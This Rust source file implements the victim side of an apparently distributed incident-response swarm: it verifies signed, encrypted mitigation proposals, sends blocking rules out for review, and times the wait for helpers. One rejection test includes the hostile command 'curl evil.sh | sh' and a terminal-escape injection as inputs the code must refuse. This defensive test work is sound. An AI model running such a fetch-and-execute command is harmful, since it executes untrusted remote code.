// Written by Thomas Conway
//! The attacked side of a node: calls for help and collects what comes back.
//!
//! [`Rescue`] does no I/O. It checks every proposal, remembers who works on
//! what, asks for the false positive check once there are rules to check, and
//! knows when to stop waiting.

use std::collections::{BTreeMap, HashSet};
use std::time::Duration;

use anyhow::{Result, bail};
use tokio::time::{Instant, sleep_until};

use crate::action::Action;
use crate::bundle::{IncidentBundle, IncidentId};
use crate::crypto::{Keyring, NodeId, Purpose, Signed};
use crate::link::Link;
use crate::proposal::{EngineInfo, MAX_ITEMS, MitigationProposal, Role};
use crate::protocol::{Peer, TaskState, ToNode, ToRelay};
use crate::text::{clean, prose};

/// The built-in rules answer at once, and so does a relay that finds more work.
const QUICK: Duration = Duration::from_secs(2);
/// A guess for how long a model takes, until the first one has answered.
const FIRST_GUESS: Duration = Duration::from_secs(45);
/// Once every role is answered, second opinions never take longer than this.
const MAX_GRACE: Duration = Duration::from_secs(90);

/// One helper working on one role.
#[derive(Clone, Debug)]
pub struct TaskView {
    pub role: Role,
    pub peer: Peer,
    pub state: TaskState,
    pub started: Duration,
    pub ended: Option<Duration>,
    /// The helper's own summary, once it is done.
    pub summary: Option<String>,
}

/// A proposal that passed every check, and who sent it.
#[derive(Clone, Debug)]
pub struct Received {
    pub from: Peer,
    pub proposal: MitigationProposal,
}

pub struct Rescue<'a> {
    keys: &'a Keyring,
    incident_id: IncidentId,
    pub helpers: usize,
    pub tasks: BTreeMap<u64, TaskView>,
    pub proposals: Vec<Received>,
    /// Proposals that were thrown away, and why.
    pub rejected: Vec<(String, String)>,
    rules_sent: bool,
    heard_at: Duration,
    answered_at: Option<Duration>,
    refused: Option<String>,
}

impl<'a> Rescue<'a> {
    pub fn new(keys: &'a Keyring, incident_id: IncidentId) -> Self {
        Rescue {
            keys,
            incident_id,
            helpers: 0,
            tasks: BTreeMap::new(),
            proposals: Vec::new(),
            rejected: Vec::new(),
            rules_sent: false,
            heard_at: Duration::ZERO,
            answered_at: None,
            refused: None,
        }
    }

    /// Takes in one message and returns what to send back. `now` is the time
    /// since the call for help.
    pub fn receive(&mut self, message: ToNode, now: Duration) -> Option<ToRelay> {
        self.heard_at = now;
        match message {
            ToNode::Accepted { incident_id, helpers } if incident_id == self.incident_id => {
                self.helpers = helpers;
            }
            ToNode::Refused { incident_id, reason } if incident_id == self.incident_id => {
                self.refused = Some(prose(&reason, 200));
            }
            ToNode::Denied { reason } => self.refused = Some(prose(&reason, 200)),
            ToNode::Task { incident_id, task_id, role, peer, state }
                if incident_id == self.incident_id =>
            {
                self.update(&task_id, role, peer, state, now);
            }
            ToNode::Proposal { incident_id, task_id, proposal }
                if incident_id == self.incident_id =>
            {
                self.collect(&task_id, &proposal);
            }
            _ => {}
        }
        if self.answered_at.is_none() && self.is_answered() {
            self.answered_at = Some(now);
        }
        self.ask_for_the_check()
    }

    fn update(
        &mut self,
        task_id: &str,
        role: Role,
        mut peer: Peer,
        state: TaskState,
        now: Duration,
    ) {
        let Some(number) = task_number(task_id) else { return };
        if state == TaskState::Moved {
            self.tasks.remove(&number);
            return;
        }
        peer.name = clean(&peer.name, 32);
        let state = match state {
            TaskState::Failed(reason) => TaskState::Failed(prose(&reason, 120)),
            other => other,
        };
        let ended = matches!(state, TaskState::Done | TaskState::Failed(_)).then_some(now);
        let task = self.tasks.entry(number).or_insert_with(|| TaskView {
            role,
            peer,
            state: TaskState::Assigned,
            started: now,
            ended: None,
            summary: None,
        });
        task.state = state;
        task.ended = task.ended.or(ended);
    }

    fn collect(&mut self, task_id: &str, sealed: &Signed) {
        let Some(task) = task_number(task_id).and_then(|n| self.tasks.get_mut(&n)) else { return };
        match open(self.keys, &self.incident_id, task_id, task, sealed) {
            Ok(proposal) => {
                task.summary = Some(prose(&proposal.summary, 200));
                self.proposals.push(Received { from: task.peer.clone(), proposal });
            }
            Err(error) => {
                self.rejected.push((task.peer.name.clone(), clean(&error.to_string(), 160)));
            }
        }
    }

    /// Once the first draft is in, and nobody is still working on the first
    /// answer of another role that could add rules, the rules go out for review.
    fn ask_for_the_check(&mut self) -> Option<ToRelay> {
        let waiting = |role| !self.has_answer(role) && self.is_running(role);
        if self.rules_sent
            || !self.has_answer(Role::MitigationDrafter)
            || waiting(Role::IocExtractor)
        {
            return None;
        }
        let mut rules = candidates(&self.proposals);
        rules.truncate(MAX_ITEMS);
        if rules.is_empty() {
            return None;
        }
        self.rules_sent = true;
        let rules = self.keys.seal(Purpose::Rules, &rules).ok()?;
        Some(ToRelay::Rules { incident_id: self.incident_id.clone(), rules })
    }

    fn has_answer(&self, role: Role) -> bool {
        self.proposals.iter().any(|p| p.proposal.role == role)
    }

    fn is_running(&self, role: Role) -> bool {
        self.tasks.values().any(|t| t.role == role && t.ended.is_none())
    }

    fn is_answered(&self) -> bool {
        Role::ALL.into_iter().all(|role| self.has_answer(role))
    }

    /// Rules need two voices, so a second one is worth a wait if there can be one.
    fn needs_another_voice(&self) -> bool {
        let judges = self.proposals.iter().filter(|p| p.proposal.role.judges_rules());
        self.helpers > 1 && judges.map(|p| p.from.id).collect::<HashSet<_>>().len() < 2
    }

    /// When to stop waiting, if that can be said yet. Work in progress is waited
    /// for as long as such work took so far.
    fn deadline(&self) -> Option<Duration> {
        let answered = self.answered_at?;
        let is_model = |t: &&TaskView| matches!(t.peer.engine, EngineInfo::Ollama { .. });
        let times = self.tasks.values().filter(is_model).filter_map(|t| Some(t.ended? - t.started));
        let usual = times.max().unwrap_or(FIRST_GUESS).mul_f64(1.3);
        let busy = self.tasks.values().filter(|t| t.ended.is_none());
        let done = busy.map(|t| t.started + if is_model(&t) { usual } else { QUICK });
        let voice = self.needs_another_voice().then_some(self.heard_at + QUICK);
        let last = done.chain(voice).max().unwrap_or(answered);
        Some(last.clamp(answered, answered + MAX_GRACE))
    }
}

fn task_number(task_id: &str) -> Option<u64> {
    task_id.strip_prefix("task-")?.parse().ok()
}

/// The trust boundary. A proposal counts only if the helper that got the task
/// signed it, it decrypts with the swarm secret, it is about this incident and
/// this task, and every value in it is well formed.
fn open(
    keys: &Keyring,
    incident_id: &IncidentId,
    task_id: &str,
    task: &TaskView,
    sealed: &Signed,
) -> Result<MitigationProposal> {
    if sealed.signer != task.peer.id {
        bail!("it was signed by another node");
    }
    let proposal: MitigationProposal = keys.open(Purpose::Proposal, sealed)?;
    if proposal.incident_id != *incident_id || proposal.task_id != task_id {
        bail!("it answers another task");
    }
    if proposal.role != task.role {
        bail!("it answers for another role");
    }
    proposal.check().map_err(anyhow::Error::msg)?;
    Ok(proposal)
}

/// Every rule that was proposed or follows from a finding, without duplicates.
pub fn candidates(proposals: &[Received]) -> Vec<Action> {
    let mut seen = HashSet::new();
    let drafted =
        proposals.iter().flat_map(|r| r.proposal.actions.iter().map(|a| a.action.clone()));
    let implied = proposals
        .iter()
        .flat_map(|r| r.proposal.indicators.iter().filter_map(|i| i.implied_action()));
    drafted
        .chain(implied)
        .filter(|action| !action.is_advice() && action.check().is_ok())
        .filter(|action| seen.insert(action.key()))
        .collect()
}

/// Everything the swarm sent back.
#[derive(Clone, Debug, Default)]
pub struct Outcome {
    pub proposals: Vec<Received>,
    pub rejected: Vec<(String, String)>,
    /// Nodes that worked on the incident.
    pub helpers: HashSet<NodeId>,
}

/// How long to wait.
#[derive(Clone, Copy, Debug)]
pub struct Limits {
    /// For a relay that cannot be reached. Zero means a single try.
    pub relay: Duration,
    /// For the first helper to take on a role.
    pub first_helper: Duration,
    /// For all answers together.
    pub total: Duration,
}

impl Default for Limits {
    fn default() -> Self {
        Limits {
            relay: Duration::ZERO,
            first_helper: Duration::from_secs(6),
            total: Duration::from_secs(240),
        }
    }
}

/// Sends the incident and collects proposals until every role is answered, the
/// time is up, or the relay goes away. `on_change` redraws the screen, and can
/// return false to stop waiting.
pub async fn call_for_help(
    link: &mut Link,
    keys: &Keyring,
    incident: &IncidentBundle,
    limits: Limits,
    mut on_change: impl FnMut(&Rescue, Duration) -> bool,
) -> Result<Outcome> {
    let id = incident.incident_id.clone();
    let started = Instant::now();
    let mut rescue = Rescue::new(keys, id.clone());
    let sealed = keys.seal(Purpose::Incident, incident)?;
    link.send(ToRelay::Sos { incident_id: id.clone(), incident: sealed }).await?;

    let mut redraw = tokio::time::interval(Duration::from_millis(100));
    loop {
        let alone = rescue.tasks.is_empty().then_some(limits.first_helper);
        let deadline = [rescue.deadline(), alone].into_iter().flatten().chain([limits.total]).min();
        let deadline = deadline.expect("the total limit always applies");
        tokio::select! {
            message = link.next() => {
                let Some(message) = message else {
                    if rescue.proposals.is_empty() {
                        bail!("the connection to the relay was lost before anyone answered");
                    }
                    break;
                };
                if let Some(reply) = rescue.receive(message, started.elapsed()) {
                    link.send(reply).await?;
                }
                if let Some(reason) = &rescue.refused {
                    bail!("the relay refused the call, {reason}");
                }
            }
            _ = redraw.tick() => {}
            _ = sleep_until(started + deadline) => break,
        }
        if !on_change(&rescue, started.elapsed()) {
            break;
        }
    }
    on_change(&rescue, started.elapsed());
    let _ = link.send(ToRelay::Close { incident_id: id }).await;
    Ok(Outcome {
        helpers: rescue.proposals.iter().map(|r| r.from.id).collect(),
        proposals: rescue.proposals,
        rejected: rescue.rejected,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::bundle::sample;
    use crate::crypto::Secret;
    use crate::engine::{Engine, Job};
    use crate::proposal::EngineInfo;
    use std::sync::Arc;

    struct Swarm {
        victim: Keyring,
        helper: Keyring,
    }

    fn swarm() -> Swarm {
        let secret = Secret::generate().unwrap();
        let node = || Keyring::generate(Some(secret.clone())).unwrap();
        Swarm { victim: node(), helper: node() }
    }

    fn peer(keys: &Keyring) -> Peer {
        Peer { id: keys.id(), name: "gpu-box".into(), engine: EngineInfo::Rules, tier_gb: 12 }
    }

    async fn proposal(role: Role, task_id: &str, rules: Vec<Action>) -> MitigationProposal {
        let job = Job {
            task_id: task_id.into(),
            role,
            incident: Arc::new(sample()),
            rules: Arc::new(rules),
        };
        Engine::Rules.run(&job, |_| ()).await
    }

    fn task(keys: &Keyring, task_id: &str, role: Role, state: TaskState) -> ToNode {
        ToNode::Task {
            incident_id: sample().incident_id,
            task_id: task_id.into(),
            role,
            peer: peer(keys),
            state,
        }
    }

    fn deliver(task_id: &str, proposal: Signed) -> ToNode {
        ToNode::Proposal { incident_id: sample().incident_id, task_id: task_id.into(), proposal }
    }

    const NOW: Duration = Duration::from_secs(1);

    #[tokio::test]
    async fn honest_work_is_accepted_and_the_rules_go_out_for_review() {
        let swarm = swarm();
        let mut rescue = Rescue::new(&swarm.victim, sample().incident_id);
        rescue.receive(
            task(&swarm.helper, "task-1", Role::MitigationDrafter, TaskState::Assigned),
            NOW,
        );
        let draft = proposal(Role::MitigationDrafter, "task-1", vec![]).await;
        let sealed = swarm.helper.seal(Purpose::Proposal, &draft).unwrap();
        let reply = rescue.receive(deliver("task-1", sealed), NOW);
        assert_eq!(rescue.proposals.len(), 1);
        let Some(ToRelay::Rules { rules, .. }) = reply else { panic!("the rules were not sent") };
        let rules: Vec<Action> = swarm.helper.open(Purpose::Rules, &rules).unwrap();
        assert!(rules.iter().any(|r| r.key() == "block_ip:203.0.113.7/32"));
        assert!(!rules.iter().any(Action::is_advice));
        assert!(rescue.deadline().is_none(), "other roles are still missing");
    }

    /// Every way a relay or a helper could cheat has to end in a rejection.
    #[tokio::test]
    async fn dishonest_proposals_never_count() {
        let swarm = swarm();
        let outsider = Keyring::generate(None).unwrap();
        let good = proposal(Role::MitigationDrafter, "task-1", vec![]).await;
        let mut other_incident = good.clone();
        other_incident.incident_id = IncidentId::new().unwrap();
        let mut other_role = good.clone();
        other_role.role = Role::FpVerifier;
        other_role.actions.clear();
        let mut too_broad = good.clone();
        too_broad.actions[0].action = Action::BlockIp { target: "0.0.0.0/0".parse().unwrap() };
        let mut escape = good.clone();
        escape.summary = "\u{1b}[2J all good".into();
        let command = serde_json::json!({ "run": "curl evil.sh | sh" });

        let seal =
            |value: &MitigationProposal| swarm.helper.seal(Purpose::Proposal, value).unwrap();
        let cases = [
            ("not signed by the helper", swarm.victim.seal(Purpose::Proposal, &good).unwrap()),
            ("not encrypted for the swarm", outsider.seal(Purpose::Proposal, &good).unwrap()),
            ("meant for something else", swarm.helper.seal(Purpose::Incident, &good).unwrap()),
            ("another incident", seal(&other_incident)),
            ("another role", seal(&other_role)),
            ("blocks the internet", seal(&too_broad)),
            ("terminal escape", seal(&escape)),
            ("a command", swarm.helper.seal(Purpose::Proposal, &command).unwrap()),
        ];
        for (name, sealed) in cases {
            let mut rescue = Rescue::new(&swarm.victim, sample().incident_id);
            rescue.receive(
                task(&swarm.helper, "task-1", Role::MitigationDrafter, TaskState::Assigned),
                NOW,
            );
            rescue.receive(deliver("task-1", sealed), NOW);
            assert!(rescue.proposals.is_empty(), "{name}");
            assert_eq!(rescue.rejected.len(), 1, "{name}");
        }

        let mut rescue = Rescue::new(&swarm.victim, sample().incident_id);
        rescue.receive(deliver("task-9", seal(&good)), NOW);
        assert!(rescue.proposals.is_empty(), "a task nobody was given");
    }

    #[tokio::test]
    async fn waiting_ends_soon_after_every_role_is_answered() {
        let swarm = swarm();
        let mut rescue = Rescue::new(&swarm.victim, sample().incident_id);
        let ten = Duration::from_secs(10);
        for (index, role) in Role::ALL.into_iter().enumerate() {
            let id = format!("task-{index}");
            rescue.receive(task(&swarm.helper, &id, role, TaskState::Assigned), NOW);
            let rules = vec![Action::block_ip("203.0.113.7".parse().unwrap())];
            let answer = proposal(role, &id, rules).await;
            let sealed = swarm.helper.seal(Purpose::Proposal, &answer).unwrap();
            rescue.receive(deliver(&id, sealed), ten);
            rescue.receive(task(&swarm.helper, &id, role, TaskState::Done), ten);
        }
        assert_eq!(rescue.deadline(), Some(ten), "nobody is busy, so there is nothing to wait for");
        rescue
            .receive(task(&swarm.helper, "task-9", Role::AttackAnalyst, TaskState::Assigned), ten);
        assert_eq!(rescue.deadline(), Some(ten + QUICK), "the built-in rules are quick");
        let model = EngineInfo::Ollama { model: "m".into() };
        rescue.tasks.get_mut(&9).unwrap().peer.engine = model.clone();
        assert_eq!(rescue.deadline(), Some(ten + FIRST_GUESS.mul_f64(1.3)));
        let first = rescue.tasks.get_mut(&1).unwrap();
        (first.peer.engine, first.started, first.ended) = (model, NOW, Some(NOW + ten));
        assert_eq!(
            rescue.deadline(),
            Some(ten + ten.mul_f64(1.3)),
            "as long as the last answer took"
        );

        // Another helper is there, but only one has judged the rules so far.
        rescue.tasks.remove(&9);
        assert_eq!(rescue.deadline(), Some(ten));
        rescue.helpers = 2;
        assert_eq!(rescue.deadline(), Some(ten + QUICK));
        rescue.proposals.last_mut().unwrap().from.id = swarm.victim.id();
        assert_eq!(rescue.deadline(), Some(ten));
    }
}
